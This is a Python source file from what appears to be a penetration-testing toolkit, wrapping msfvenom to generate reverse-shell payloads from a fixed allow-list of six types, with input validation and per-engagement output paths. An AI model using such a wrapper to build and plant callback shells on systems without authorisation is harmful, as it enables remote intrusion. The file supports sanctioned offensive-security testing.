"""msfvenom binary-payload wrapper. Curated 6-entry payload picker;
no free-form payload strings."""
from __future__ import annotations

import re
from dataclasses import dataclass
from typing import Literal

from pentk_core.config import _resolve_home
from pentk_core.proxy import ProxyConfig
from pentk_core.validators import validate_lhost, validate_port
from pentk_runner.egress import apply_egress
from pentk_runner.tools.base import Finding

_VALID_PAYLOADS = frozenset({
    "linux/x64/shell_reverse_tcp",
    "windows/x64/shell_reverse_tcp",
    "php/reverse_php",
    "java/jsp_shell_reverse_tcp",
    "python/shell_reverse_tcp",
    "linux/x64/shellcode_reverse_tcp",
})

_VALID_FORMATS = frozenset({"elf", "exe", "raw", "php", "jsp", "py"})

_FILENAME_RE = re.compile(r"^[a-zA-Z0-9._-]{1,64}$")


@dataclass(frozen=True)
class MsfvenomArgs:
    payload_type: Literal[
        "linux/x64/shell_reverse_tcp",
        "windows/x64/shell_reverse_tcp",
        "php/reverse_php",
        "java/jsp_shell_reverse_tcp",
        "python/shell_reverse_tcp",
        "linux/x64/shellcode_reverse_tcp",
    ]
    lhost: str
    lport: int
    format: Literal["elf", "exe", "raw", "php", "jsp", "py"]
    out_filename: str
    engagement_id: int

    def __post_init__(self) -> None:
        if self.payload_type not in _VALID_PAYLOADS:
            raise ValueError(
                f"payload_type must be one of {sorted(_VALID_PAYLOADS)}; got {self.payload_type!r}"
            )
        if self.format not in _VALID_FORMATS:
            raise ValueError(
                f"format must be one of {sorted(_VALID_FORMATS)}; got {self.format!r}"
            )
        if not _FILENAME_RE.fullmatch(self.out_filename):
            raise ValueError(
                f"out_filename must match {_FILENAME_RE.pattern}; got {self.out_filename!r}"
            )
        validate_lhost(self.lhost)
        validate_port(self.lport)


def _resolved_out_path(args: MsfvenomArgs):
    home = _resolve_home()
    eng_dir = home / "payloads" / str(args.engagement_id)
    return eng_dir / args.out_filename


class MsfvenomWrapper:
    name = "msfvenom"

    def build_command(self, args: MsfvenomArgs, egress: str, proxy: ProxyConfig | None) -> list[str]:
        # msfvenom always runs direct (per Plan 3 design); egress/proxy accepted to satisfy
        # the ToolWrapper Protocol but intentionally ignored.
        out_path = _resolved_out_path(args)
        out_path.parent.mkdir(parents=True, exist_ok=True)
        cmd: list[str] = [
            "msfvenom",
            "-p", args.payload_type,
            f"LHOST={args.lhost}",
            f"LPORT={args.lport}",
            "-f", args.format,
            "-o", str(out_path),
        ]
        return apply_egress(cmd, "direct", None)

    def parse_output(self, raw_stdout: str, raw_stderr: str, *, _args: MsfvenomArgs | None = None) -> list[Finding]:
        if _args is None:
            return []
        out_path = _resolved_out_path(_args)
        if not out_path.exists() or not out_path.is_file():
            return []
        return [Finding(
            kind="payload_binary",
            data={
                "path": str(out_path),
                "payload_type": _args.payload_type,
                "format": _args.format,
                "lhost": _args.lhost,
                "lport": _args.lport,
                "size_bytes": out_path.stat().st_size,
            },
            # host_address intentionally None: msfvenom is a generator, not a finding about a host
            # (lhost is the callback target, not the exploited host). Convention from Plan 3 Task 1.
        )]
